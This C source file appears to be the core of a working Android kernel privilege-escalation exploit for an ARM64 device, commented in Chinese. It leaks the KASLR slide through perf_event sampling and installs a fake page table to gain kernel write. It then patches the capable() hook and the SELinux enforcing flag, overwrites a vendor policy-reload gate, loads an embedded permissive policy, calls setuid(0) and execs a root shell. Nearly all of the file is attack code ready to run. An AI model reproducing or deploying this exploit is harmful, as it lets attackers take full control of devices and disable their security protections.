/* SPDX-License-Identifier: AGPL-3.0-only */
/* rootchain.c (slim) — rootloop 所需的最少代码
 * 保留：perf KASLR slide、fake-PGD 安装链、setuid 验证、rootloop 编排。
 * 历史探测/实验模式已归档到 archive/20251128-cleanup-src-full.tar.gz。
 */
#include "common.h"
#include <zlib.h>
#include <linux/perf_event.h>
#include <sys/ioctl.h>

/* 链安装用到的静态地址常量 */
#define IMG_PHYS_BASE2        0x40080000ULL
#define STATIC_TEXT_BASE2     0xffffff8008080000ULL
#define STATIC_HOOK_CAPABLE   0xffffff8009d01f90ULL

/* slide.c 需要（原定义在 fops.c） */
void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}


int kaslr_done;
int kaslr_step;
uint64_t kaslr_base;
uint64_t kaslr_slide;

/* 对 mm M 安装 fake PGD：*(M+MM_PGD_OFF) = base + PGD_PAGE_KERNEL_OFF */
static int chain_install_pgd_delay(uintptr_t base, uintptr_t M, int delay_usec) {
  page_base = base;
  fake_lock = base;
  slide_write_target = M + MM_PGD_OFF;
  slide_write_value = base + PGD_PAGE_KERNEL_OFF;
  slide_write_active = 1;
  slide_route_delay_usec = delay_usec;
  pid_t w = SYSCHK(fork());
  if (w == 0) { uint64_t ok = slide_write_test_run(); _exit(ok ? 0 : 1); }
  int st = 0;
  SYSCHK(waitpid(w, &st, 0));
  return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}


static int dr_try_root(const char *tag) {
  errno = 0;
  long r = syscall(SYS_setuid, 0);
  int e = errno;
  pr_info("dataroot: [%s] setuid(0) ret=%ld errno=%d uid=%d euid=%d\n",
          tag, r, e, (int)getuid(), (int)geteuid());
  if (r == 0 || getuid() == 0) {
    syscall(SYS_setgid, 0);
    return 0;
  }
  return -1;
}

#define PERF_STATIC_ENTRY_PAGE  0x0ULL
#define PERF_STATIC_GETPID_PAGE 0x2400000ULL
int perf_slide_run(uintptr_t *out_slide) {
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 100;
  pe.sample_type = PERF_SAMPLE_IP;
  pe.disabled = 1;
  pe.exclude_user = 1;
  pe.exclude_kernel = 0;
  pe.exclude_hv = 1;
  pe.wakeup_events = 1;
  int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0UL);
  if (fd < 0) { pr_warning("perf_event_open failed errno=%d\n", errno); return -1; }
  size_t pg = 4096, map_sz = pg * 9;
  void *map = mmap(NULL, map_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (map == MAP_FAILED) { close(fd); return -1; }
  struct perf_event_mmap_page *meta = (struct perf_event_mmap_page *)map;
  uint8_t *data = (uint8_t *)map + pg;
  size_t data_sz = map_sz - pg;
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  for (int i = 0; i < 300000; i++) syscall(__NR_getpid);
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  static struct { uint64_t s; int v; } votes[128];
  int nv = 0, samples = 0, kern = 0, candpass = 0;
  uint64_t head = meta->data_head;
  __sync_synchronize();
  uint64_t tail = 0;
  while (tail < head && samples < 20000) {
    struct perf_event_header *h = (struct perf_event_header *)(data + (tail % data_sz));
    if (h->size == 0) break;
    if (h->type == PERF_RECORD_SAMPLE) {
      uint8_t *pp = (uint8_t *)h + sizeof(*h);
      uint64_t ip = *(uint64_t *)pp;
      samples++;
      if (ip >= 0xffffff8000000000ULL) {
        kern++;
        uint64_t ipage = ip & ~0x1fffffULL;
        uint64_t cand[2];
        /* 静态基址非 2MB 对齐：必须用静态函数所在 2MB 页的对齐 VA 相减 */
        cand[0] = ipage - ((STATIC_TEXT_BASE2 + PERF_STATIC_ENTRY_PAGE) & ~0x1fffffULL);
        cand[1] = ipage - ((STATIC_TEXT_BASE2 + PERF_STATIC_GETPID_PAGE) & ~0x1fffffULL);
        for (int k = 0; k < 2; k++) {
          uint64_t sl = cand[k];
          if (sl == 0 || sl > 0x4000000000ULL || (sl & 0x1fffffULL) != 0) continue;
          candpass++;
          int found = -1;
          for (int j = 0; j < nv; j++) if (votes[j].s == sl) { found = j; break; }
          if (found < 0 && nv < 128) { votes[nv].s = sl; votes[nv].v = 1; nv++; }
          else if (found >= 0) votes[found].v++;
        }
      }
    }
    tail += h->size;
  }
  meta->data_tail = head;
  munmap(map, map_sz);
  close(fd);
  pr_info("perf diag: samples=%d kern=%d candpass=%d nv=%d\n", samples, kern, candpass, nv);
  int best = -1;
  for (int j = 0; j < nv; j++) if (best < 0 || votes[j].v > votes[best].v) best = j;
  if (best < 0) { pr_warning("perf slide: no candidates (samples=%d)\n", samples); return -1; }
  pr_info("perf slide: samples=%d cands=%d best_votes=%d/%d\n", samples, nv, votes[best].v, samples);
  if (votes[best].v < 5) { pr_warning("perf slide: weak vote\n"); return -1; }
  *out_slide = (uintptr_t)votes[best].s;
  return 0;
}

/* ===== rootloop：worker 隔离多 attempt + capable/SELinux 双写 + 稳定 root shell =====
 * 每次 attempt 在独立 worker 中做 prepare(SLIDE) + 一次链安装 fake PGD +
 * agent 拷贝（16B capable 自指 + 1B enforcing=0）。miss 时 worker 退出回收，安全重试。
 * 命中后父进程 setuid(0) 进入 root shell；worker 常驻持有 agent/reclaim fd，
 * 保证 fake PGD 页不被释放。fake PGD 只映射 block1，rmap 遍历安全，设备不崩。 */
static uintptr_t rootloop_slide = 0;

/* vendor 策略重载门禁函数（security_load_policy 内，initialized=1 时调用） */
#define STATIC_POLICY_GATE_VA 0xffffff800954f258ULL
static int g_rootloop_gate_mode = 0;


static int rootloop_attempt_child(int wfd) {
  int gate_mode = g_rootloop_gate_mode;
  uintptr_t cap_va = STATIC_HOOK_CAPABLE + rootloop_slide;
  uint8_t cap_patch[16];
  memcpy(cap_patch, &cap_va, 8);
  memcpy(cap_patch + 8, &cap_va, 8);
  uint64_t cap_phys = IMG_PHYS_BASE2 + (STATIC_HOOK_CAPABLE - STATIC_TEXT_BASE2);
  uint64_t enf_phys = IMG_PHYS_BASE2 + 0x1c82af9ULL;
  /* mov w0,#0 ; ret：把 vendor 门禁函数改成直接返回 0（允许运行时策略重载） */
  uint8_t gate_patch[8] = {0x00, 0x00, 0x80, 0x52, 0xc0, 0x03, 0x5f, 0xd6};
  uint64_t gate_phys = IMG_PHYS_BASE2 + (STATIC_POLICY_GATE_VA - STATIC_TEXT_BASE2);
  uintptr_t base = prepare_controlled_page(PAGE_PAYLOAD_SLIDE);
  if (!base) return 1;
  int s1 = -1, s2 = -1;
  pid_t ag = -1;
  uintptr_t M = spawn_dual_write_agent_and_leak(&s1, &s2,
      gate_mode ? (uintptr_t)gate_phys : (uintptr_t)cap_phys,
      gate_mode ? 8 : 16, (uintptr_t)enf_phys, 1, &ag);
  if (M == (uintptr_t)-1 || s1 < 0 || s2 < 0) return 1;
  int code = chain_install_pgd_delay(base, M, 50000);
  pr_info("rootloop: chain code=%d\n", code);
  if (code != 0) {
    close(s1); close(s2);
    kill(ag, SIGKILL); waitpid(ag, NULL, 0);
    return 1;
  }
  uint8_t buf[24];
  size_t nsend;
  if (gate_mode) {
    memcpy(buf, gate_patch, 8);
    buf[8] = 0;                /* enforcing = 0 */
    nsend = 9;
  } else {
    memcpy(buf, cap_patch, 16);
    buf[16] = 0;               /* enforcing = 0 */
    nsend = 17;
  }
  ssize_t w = send(s1, buf, nsend, 0);
  usleep(300000);
  int alive = (waitpid(ag, NULL, WNOHANG) == 0);
  pr_success("rootloop: send=%zd agent_alive=%d\n", w, alive);
  if (!alive) { close(s1); close(s2); return 1; }
  unsigned char out[9];
  out[0] = 'S';
  memcpy(out + 1, &M, 8);
  ssize_t x = write(wfd, out, sizeof(out)); (void)x;
  close(wfd);
  /* 脱离 adb 会话：重定向 stdio，避免持有 pty 导致 adb shell 不退出 */
  int dn = open("/dev/null", O_RDWR);
  if (dn >= 0) { dup2(dn, 0); dup2(dn, 1); dup2(dn, 2); if (dn > 2) close(dn); }
  for (;;) pause();
}
/* 写 /proc/self/attr/<name> 设置 SELinux 进程属性（permissive 下用于 domain 切换）。
 * 返回 0 成功；失败保留 errno。 */
static int selinux_write_attr(const char *name, const char *ctx) {
  char path[128];
  snprintf(path, sizeof(path), "/proc/self/attr/%s", name);
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  size_t len = strlen(ctx);
  ssize_t n = write(fd, ctx, len);
  int e = errno;
  close(fd);
  if (n != (ssize_t)len) { errno = e; return -1; }
  return 0;
}

/* 用 /sys/fs/selinux/context 检查一个 context 字符串在当前策略中是否有效
 * （selinuxfs check_context 接口，不改变当前进程上下文）。 */
static int selinux_check_context(const char *ctx) {
  int fd = open("/sys/fs/selinux/context", O_WRONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  size_t len = strlen(ctx);
  ssize_t n = write(fd, ctx, len);
  int e = errno;
  close(fd);
  if (n != (ssize_t)len) { errno = e; return -1; }
  return 0;
}

/* 日志：打印当前域与 exec 目标域。 */
static void log_secontext(const char *tag) {
  char cur[128] = {0}, ex[128] = {0};
  int fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) { ssize_t r = read(fd, cur, sizeof(cur) - 1); (void)r; close(fd); }
  fd = open("/proc/self/attr/exec", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) { ssize_t r = read(fd, ex, sizeof(ex) - 1); (void)r; close(fd); }
  pr_success("%s: secontext current='%s' exec='%s'\n", tag, cur, ex);
}

/* 第二次 chain hit：把 vendor 的策略重载门禁函数改成 mov w0,#0; ret。
 * 命中后 worker 常驻（与第一次 hit 相同），保证 fake PGD 页不被释放。 */
static int rootloop_patch_gate_phase(int maxatt) {
  g_rootloop_gate_mode = 1;
  int hit = 0;
  for (int att = 1; att <= maxatt; att++) {
    pr_info("rootloop: gate attempt %d/%d\n", att, maxatt);
    int pf[2];
    if (pipe(pf) != 0) break;
    pid_t w = fork();
    if (w == 0) {
      close(pf[0]);
      setsid();
      signal(SIGHUP, SIG_IGN);
      signal(SIGTERM, SIG_IGN);
      signal(SIGINT, SIG_IGN);
      signal(SIGPIPE, SIG_IGN);
      int rc = rootloop_attempt_child(pf[1]);
      _exit(rc);
    }
    close(pf[1]);
    unsigned char rb[9] = {0};
    size_t g = 0;
    while (g < sizeof(rb)) {
      ssize_t r = read_timeout_ms(pf[0], rb + g, sizeof(rb) - g, 120000);
      if (r <= 0) break;
      g += (size_t)r;
    }
    close(pf[0]);
    if (g == sizeof(rb) && rb[0] == 'S') {
      hit = 1;
      pr_success("rootloop: GATE PATCH HIT attempt=%d\n", att);
      break;
    }
    kill(w, SIGKILL);
    waitpid(w, NULL, 0);
    usleep(200000);
  }
  g_rootloop_gate_mode = 0;
  return hit ? 0 : -1;
}

/* 内嵌策略（src/policy_blob.S .incbin build/policy_ksu.bin） */
extern const unsigned char policy_blob_start[];
extern const unsigned char policy_blob_end[];

/* 解压内嵌 gzip 策略，再写入 /sys/fs/selinux/load（需先打 gate 补丁）。 */
static int rootloop_load_embedded_policy(void) {
  size_t clen = (size_t)(policy_blob_end - policy_blob_start);
  if (clen < 32) { pr_warning("rootloop: embedded policy too small (%zu)\n", clen); return -1; }
  size_t cap = 8u << 20;                 /* SELinux binary policy < 8 MiB */
  unsigned char *raw = malloc(cap);
  if (!raw) { pr_warning("rootloop: oom for policy\n"); return -1; }
  z_stream zs;
  memset(&zs, 0, sizeof(zs));
  if (inflateInit2(&zs, 15 + 16) != Z_OK) {   /* gzip wrapper */
    pr_warning("rootloop: inflateInit2 failed\n"); free(raw); return -1;
  }
  zs.next_in = (Bytef *)policy_blob_start;
  zs.avail_in = (uInt)clen;
  zs.next_out = raw;
  zs.avail_out = (uInt)cap;
  int rc = inflate(&zs, Z_FINISH);
  uLong raw_len = zs.total_out;
  inflateEnd(&zs);
  if (rc != Z_STREAM_END || raw_len < 4096) {
    pr_warning("rootloop: policy inflate failed rc=%d produced=%lu\n",
               rc, (unsigned long)raw_len);
    free(raw); return -1;
  }
  int out = open("/sys/fs/selinux/load", O_WRONLY | O_CLOEXEC);
  if (out < 0) { pr_warning("rootloop: open load errno=%d\n", errno); free(raw); return -1; }
  errno = 0;
  ssize_t w = write(out, raw, raw_len);
  int e = errno;
  close(out);
  pr_success("rootloop: embedded policy load rc=%zd errno=%d size=%lu (compressed=%zu)\n",
             w, e, (unsigned long)raw_len, clen);
  free(raw);
  return (w == (ssize_t)raw_len) ? 0 : -1;
}

int rootloop_run(void) {
  uintptr_t slide = 0;
  if (perf_slide_run(&slide) != 0) { pr_error("rootloop: slide failed\n"); return 1; }
  rootloop_slide = slide;
  pr_success("rootloop: SLIDE=%016zx\n", slide);
  int maxatt = 8;
  const char *ea = getenv("EXPLOIT_ROOT_ATTEMPTS");
  if (ea && atoi(ea) > 0) maxatt = atoi(ea);
  int hit = 0;
  for (int att = 1; att <= maxatt; att++) {
    pr_info("rootloop: attempt %d/%d\n", att, maxatt);
    int pf[2];
    if (pipe(pf) != 0) break;
    pid_t w = fork();
    if (w == 0) {
      close(pf[0]);
      setsid();
      signal(SIGHUP, SIG_IGN);
      signal(SIGTERM, SIG_IGN);
      signal(SIGINT, SIG_IGN);
      signal(SIGPIPE, SIG_IGN);
      int rc = rootloop_attempt_child(pf[1]);
      _exit(rc);
    }
    close(pf[1]);
    unsigned char rb[9] = {0};
    size_t g = 0;
    while (g < sizeof(rb)) {
      ssize_t r = read_timeout_ms(pf[0], rb + g, sizeof(rb) - g, 120000);
      if (r <= 0) break;
      g += (size_t)r;
    }
    close(pf[0]);
    if (g == sizeof(rb) && rb[0] == 'S') {
      hit = 1;
      pr_success("rootloop: HIT attempt=%d (worker lingering)\n", att);
      break;
    }
    pr_info("rootloop: attempt %d missed (safe), retry\n", att);
    kill(w, SIGKILL);
    waitpid(w, NULL, 0);
    usleep(200000);
  }
  if (!hit) { pr_warning("rootloop: all attempts missed this boot\n"); return 1; }
  int rooted = 0;
  for (int t = 0; t < 20; t++) { usleep(150000); if (dr_try_root("rootloop") == 0) { rooted = 1; break; } }
  if (!rooted) { pr_warning("rootloop: root not achieved\n"); return 1; }
  char eb[8] = {0};
  int rfd = open("/sys/fs/selinux/enforce", O_RDONLY);
  if (rfd >= 0) { ssize_t rn = read(rfd, eb, 7); close(rfd); (void)rn; }
  pr_success("rootloop: ROOT OK uid=%d euid=%d selinux='%s'\n",
             (int)getuid(), (int)geteuid(), eb);
  /* 降低回收压力 */
  {
    int sw = open("/proc/sys/vm/swappiness", O_WRONLY);
    if (sw >= 0) { ssize_t wr = write(sw, "0", 1); (void)wr; close(sw); }
  }
  {
    int pfd = open("/data/local/tmp/root_proof", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (pfd >= 0) {
      char pb[192];
      int pn = snprintf(pb, sizeof(pb), "uid=%d euid=%d gid=%d pid=%d selinux=%s rootloop=1\n",
                        (int)getuid(), (int)geteuid(), (int)getgid(), (int)getpid(), eb);
      ssize_t pw = write(pfd, pb, (size_t)pn); (void)pw;
      close(pfd);
    }
  }
  /* 动态注入 ksu 域（参考 KernelSU：ksu 域 permissive + 允许一切；
   * 这里用工厂策略改名 kernel->ksu 并置 permissive 位，等价于放宽约束）。
   * 无 fallback：注入失败就保持当前域。 */
  int injected = 0;
  if (rootloop_patch_gate_phase(maxatt) != 0) {
    pr_warning("rootloop: gate patch missed; cannot inject ksu domain\n");
  } else if (rootloop_load_embedded_policy() != 0) {
    pr_warning("rootloop: embedded policy load failed; cannot inject ksu domain\n");
  } else if (selinux_check_context("u:r:ksu:s0") != 0) {
    pr_warning("rootloop: ksu context invalid in loaded policy (errno=%d)\n", errno);
  } else if (selinux_write_attr("exec", "u:r:ksu:s0") != 0) {
    pr_warning("rootloop: attr/exec ksu failed errno=%d\n", errno);
  } else {
    pr_success("rootloop: using domain u:r:ksu:s0 (embedded policy, via attr/exec)\n");
    log_secontext("rootloop");
    injected = 1;
  }
  if (!injected) {
    pr_warning("rootloop: ksu-domain injection failed; staying in current domain "
               "(uid=0 + permissive)\n");
  }
  pr_success("rootloop: entering root shell (device should stay until reboot)\n");
  char *argv[] = { "/system/bin/sh", "-i", NULL };
  extern char **environ;
  execve("/system/bin/sh", argv, environ);
  pr_warning("rootloop: execve sh failed errno=%d, lingering\n", errno);
  for (;;) sleep(3600);
}
